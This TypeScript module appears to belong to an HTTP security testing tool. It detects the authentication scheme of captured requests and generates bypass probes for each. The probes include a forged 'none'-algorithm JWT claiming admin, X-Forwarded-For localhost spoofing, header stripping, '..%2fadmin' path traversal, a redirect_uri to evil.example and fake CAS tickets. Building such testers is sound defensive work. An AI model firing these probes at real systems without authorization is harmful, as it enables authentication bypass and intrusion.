import type { ComposeRequest, Headers, Transaction } from './model'
import type { BypassVariant } from './bypass'

export type AuthModule =
    | 'auth::jwt'
    | 'auth::oauth2_oidc'
    | 'auth::saml'
    | 'auth::wsfed'
    | 'auth::cas'
    | 'auth::chain'
    | 'auth::common'

const header = (headers: Headers, name: string): string | undefined =>
    Object.entries(headers).find(([k]) => k.toLowerCase() === name.toLowerCase())?.[1]

const jwtRe = /eyJ[\w-]+\.[\w-]+\.[\w-]*/
const contains = (re: RegExp, ...values: (string | undefined)[]) =>
    values.some((value) => value !== undefined && re.test(value))

/** Detect which authentication modules apply to a captured transaction. */
export function detectAuthModules(t: Transaction): AuthModule[] {
    const modules: AuthModule[] = []
    const all = { ...(t.requestHeaders ?? {}), ...(t.responseHeaders ?? {}) }
    const authz = header(all, 'authorization') ?? ''
    const wwwAuth = header(all, 'www-authenticate') ?? ''
    const cookie = header(all, 'cookie') ?? header(all, 'set-cookie') ?? ''
    const location = header(all, 'location') ?? ''
    const body = `${t.requestBody ?? ''}\n${t.responseBody ?? ''}`
    const url = t.url?.toLowerCase() ?? ''

    const jwtLike = contains(jwtRe, authz, cookie)
    const bearer = /^bearer\s/i.test(authz)
    const basic = /^basic\s/i.test(authz)

    if (jwtLike) modules.push('auth::jwt')
    if (bearer && !jwtLike) modules.push('auth::oauth2_oidc')
    if (
        !modules.includes('auth::oauth2_oidc') &&
        (/access_token|openid-configuration/i.test(body) ||
            /bearer/i.test(wwwAuth) ||
            /oauth/i.test(location))
    )
        modules.push('auth::oauth2_oidc')
    if (/SAMLRequest|SAMLResponse|urn:oasis:names:tc:SAML:2.0:/i.test(body))
        modules.push('auth::saml')
    if (/wa=|wresult|wsfed|WS-Federation/i.test(body) || /wsfed/i.test(url))
        modules.push('auth::wsfed')
    if (/[?&]ticket=/.test(url) || /cas/i.test(url)) modules.push('auth::cas')
    const signals = [bearer, basic, !!wwwAuth, /cookie/i.test(Object.keys(all).join(','))].filter(
        Boolean
    ).length
    if (signals >= 2) modules.push('auth::chain')
    modules.push('auth::common')
    return modules
}

/** Same request with a new raw path, keeping its query string. */
function withPath(request: ComposeRequest, path: string): ComposeRequest {
    const url = new URL(request.url)
    const q = path.indexOf('?')
    if (q >= 0) {
        url.pathname = path.slice(0, q)
        url.search = path.slice(q)
    } else {
        url.pathname = path
    }
    return { ...request, url: url.toString() }
}

/** Same request with one header replaced (or added). */
function withHeader(request: ComposeRequest, name: string, value: string): ComposeRequest {
    const headers = Object.fromEntries(
        Object.entries(request.headers).filter(([key]) => key.toLowerCase() !== name.toLowerCase())
    )
    return { ...request, headers: { ...headers, [name]: value } }
}

/** Same request without the named header. */
function withoutHeader(request: ComposeRequest, name: string): ComposeRequest {
    const headers = Object.fromEntries(
        Object.entries(request.headers).filter(([key]) => key.toLowerCase() !== name.toLowerCase())
    )
    return { ...request, headers }
}

/** One fuzz probe per supported security module; `auth::common` is always present. */
export function securityVariants(request: ComposeRequest, module: AuthModule): BypassVariant[] {
    const variants: BypassVariant[] = []
    const push = (label: string, req: ComposeRequest) => variants.push({ label, request: req })

    /** Cross-cutting probes that apply to every authenticated request. */
    const shared: [string, ComposeRequest][] = [
        ['Strip Authorization', withoutHeader(request, 'authorization')],
        ['X-Forwarded-For spoof', withHeader(request, 'x-forwarded-for', '127.0.0.1')],
        ['X-Original-URL override', withHeader(request, 'x-original-url', request.url)],
        ['Method swap', { ...request, method: request.method === 'GET' ? 'POST' : 'GET' }]
    ]
    for (const [label, req] of shared) push(label, req)

    const base = new URL(request.url).pathname
    const session = `session=${encodeURIComponent(request.url)}`
    if (module === 'auth::jwt') {
        push(
            'JWT: none algorithm',
            withHeader(
                request,
                'authorization',
                'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.'
            )
        )
        push('JWT: path traversal', withPath(request, `/${base.replace(/^\/+/, '')}/..%2fadmin`))
    } else if (module === 'auth::oauth2_oidc') {
        push('OAuth: introspection bypass', withHeader(request, 'authorization', 'Bearer invalid'))
        push('OAuth: redirect URI', withPath(request, `${base}?redirect_uri=https://evil.example`))
    } else if (module === 'auth::saml') {
        push('SAML: force consumer URL', withHeader(request, 'content-type', 'application/saml'))
        push(
            'SAML: replay request',
            withPath(request, `${base}?SAMLRequest=${encodeURIComponent(session)}`)
        )
    } else if (module === 'auth::wsfed') {
        push('WS-Fed: sign-in wa', withPath(request, `${base}?wa=wsignin1.0`))
        push('WS-Fed: wherereferrer', withHeader(request, 'referer', request.url))
    } else if (module === 'auth::cas') {
        push('CAS: service ticket', withPath(request, `${base}?ticket=ST-fake`))
        push('CAS: renew', withPath(request, `${base}?ticket=ST-fake&renew=true`))
    } else if (module === 'auth::chain') {
        push('Chain: drop secondary auth', withoutHeader(request, 'authorization'))
        push('Chain: clear cookies', withHeader(request, 'cookie', ''))
    }
    // auth::common: only the shared cross-cutting probes above.
    return variants
}
